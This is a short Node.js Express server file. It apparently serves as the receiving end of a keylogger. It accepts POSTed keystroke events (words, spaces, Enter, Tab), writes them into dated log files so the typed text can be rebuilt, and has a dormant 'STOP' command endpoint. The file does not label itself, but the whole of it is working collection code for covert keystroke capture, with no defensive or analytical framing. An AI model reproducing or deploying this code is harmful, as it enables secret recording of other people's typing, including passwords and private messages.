import express from "express";
import fs from "fs";
import { EventType } from "./types.js";

const app = express();

const logDir = "./logs";
const logFileName = `${logDir}/${new Date().toISOString().split("T")[0]}.txt`;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));

app.listen(3000, () => {
  console.log("Server is running on port 3000");
});

app.post("/", (req, res) => {
  const body = req.body;
  if (body.eventType == EventType.WORD) {
    fs.appendFileSync(logFileName, body.data);
  } else if (body.eventType == EventType.SPACE) {
    fs.appendFileSync(logFileName, " ");
  } else if (body.eventType == EventType.ENTER) {
    fs.appendFileSync(logFileName, "\n");
  } else if (body.eventType == EventType.TAB) {
    fs.appendFileSync(logFileName, "[TAB]");
  }
  console.log(body);
  res.sendStatus(200);
  res.end();
});

app.get("/status", (req, res) => {
  if (false) {
    res.status(200).json({ eventType: EventType.STOP });
    res.end();
  }
});
